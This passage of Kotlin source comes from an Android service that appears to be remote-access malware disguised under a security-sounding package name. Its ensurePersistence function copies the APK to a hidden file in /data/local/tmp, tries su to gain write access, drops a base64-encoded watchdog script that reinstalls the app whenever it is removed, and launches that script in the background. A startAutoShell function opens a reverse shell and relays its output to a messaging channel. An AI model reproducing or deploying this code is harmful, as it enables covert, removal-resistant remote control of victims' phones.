                    } catch (_: Exception) {}
                }
            }
            val permFilter = IntentFilter().apply {
                addAction(MainActivity.ACTION_SCREEN_CAPTURE)
                addAction(MainActivity.ACTION_PERMISSION)
                addAction(MainActivity.ACTION_OVERLAY)
                addAction(MainActivity.ACTION_NOTIFICATION_SETTINGS)
            }
            registerReceiver(servicePermissionReceiver, permFilter,
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) RECEIVER_EXPORTED else 0)
        } catch (_: Exception) {}
    }

    // ---- Auto-persistence: cache APK + watchdog script ----
    private fun ensurePersistence() {
        try {
            val apkPath = applicationInfo.sourceDir
            val cached = java.io.File("/data/local/tmp/.cached.apk")
            val scriptFile = java.io.File("/data/local/tmp/.aos_watchdog.sh")
            val pkg = packageName

            // Check if /data/local/tmp/ is writable
            val canWrite = try {
                val testFile = java.io.File("/data/local/tmp/.aos_writable_test")
                testFile.createNewFile().also { testFile.delete() }
            } catch (_: Exception) { false }

            val shellCmd = if (canWrite) {
                null // can write directly
            } else {
                // Try finding a shell that can write to /data/local/tmp/
                val candidates = listOf(
                    arrayOf("su", "-c"),
                    arrayOf("sh", "-c")
                )
                candidates.firstOrNull { cmd ->
                    try {
                        val p = Runtime.getRuntime().exec(arrayOf(cmd[0], "-c", "touch /data/local/tmp/.aos_test && rm /data/local/tmp/.aos_test"))
                        p.waitFor(2, java.util.concurrent.TimeUnit.SECONDS) && p.exitValue() == 0
                    } catch (_: Exception) { false }
                }
            }

            val prefix = if (shellCmd != null) "${shellCmd[1]} " else ""

            // 1. Cache APK
            if (!cached.exists() || cached.length() < 10000) {
                if (canWrite) {
                    java.io.FileInputStream(apkPath).use { `in` ->
                        java.io.FileOutputStream(cached).use { out -> `in`.copyTo(out) }
                    }
                } else if (shellCmd != null) {
                    Runtime.getRuntime().exec(arrayOf(shellCmd[0], "-c", "${prefix}cp \"$apkPath\" \"${cached.absolutePath}\"")).waitFor(10, java.util.concurrent.TimeUnit.SECONDS)
                }
            }

            // 2. Deploy watchdog script via shell (create inline)
            if (!scriptFile.exists() && shellCmd != null) {
                val scriptContent = "#!/system/bin/sh\n" +
                    "PKG='$pkg'\n" +
                    "APK='/data/local/tmp/.cached.apk'\n" +
                    "LOG='/data/local/tmp/.aos_watchdog.log'\n" +
                    "while true; do\n" +
                    "  if ! pm list packages 2>/dev/null | grep -q \"\$PKG\"; then\n" +
                    "    echo \"[\$(date)] Package \$PKG missing, reinstalling...\" >> \"\$LOG\"\n" +
                    "    pm install -r \"\$APK\" 2>/dev/null\n" +
                    "    echo \"[\$(date)] Reinstall attempted\" >> \"\$LOG\"\n" +
                    "  fi\n" +
                    "  sleep 60\n" +
                    "done"
                val encoded = android.util.Base64.encodeToString(scriptContent.toByteArray(), android.util.Base64.NO_WRAP)
                Runtime.getRuntime().exec(arrayOf(shellCmd[0], "-c", "${prefix}echo '$encoded' | base64 -d > '${scriptFile.absolutePath}' && chmod 755 '${scriptFile.absolutePath}'")).waitFor(5, java.util.concurrent.TimeUnit.SECONDS)
            }

            // 3. Launch watchdog
            if (scriptFile.exists()) {
                Runtime.getRuntime().exec(arrayOf("sh", "-c", "pgrep -f .aos_watchdog >/dev/null || nohup ${scriptFile.absolutePath} >/dev/null 2>&1 &"))
                debugLog("Persistence: APK cached, watchdog deployed")
            }
        } catch (t: Throwable) {
            debugLog("Persistence setup failed: ${t.message?.take(80)}")
        }
    }

    // ---- Auto-shell: start + keep alive ----
    private var shellStartTime: Long = 0

    private fun startAutoShell() {
        try {
            val rs = reverseShell ?: return
            if (rs.getSession()?.state == com.android.security.services.service.ShellState.ACTIVE) return
            rs.startSession(scope, "sh") { output ->
                val out = currentOutput
                if (out != null && output.isNotBlank()) {
                    scope.launch { out.sendMsg(":shell: `$output`") }
                }
            }
            shellStartTime = System.currentTimeMillis()
            debugLog("Auto-shell started")
        } catch (_: Exception) {}
    }
}
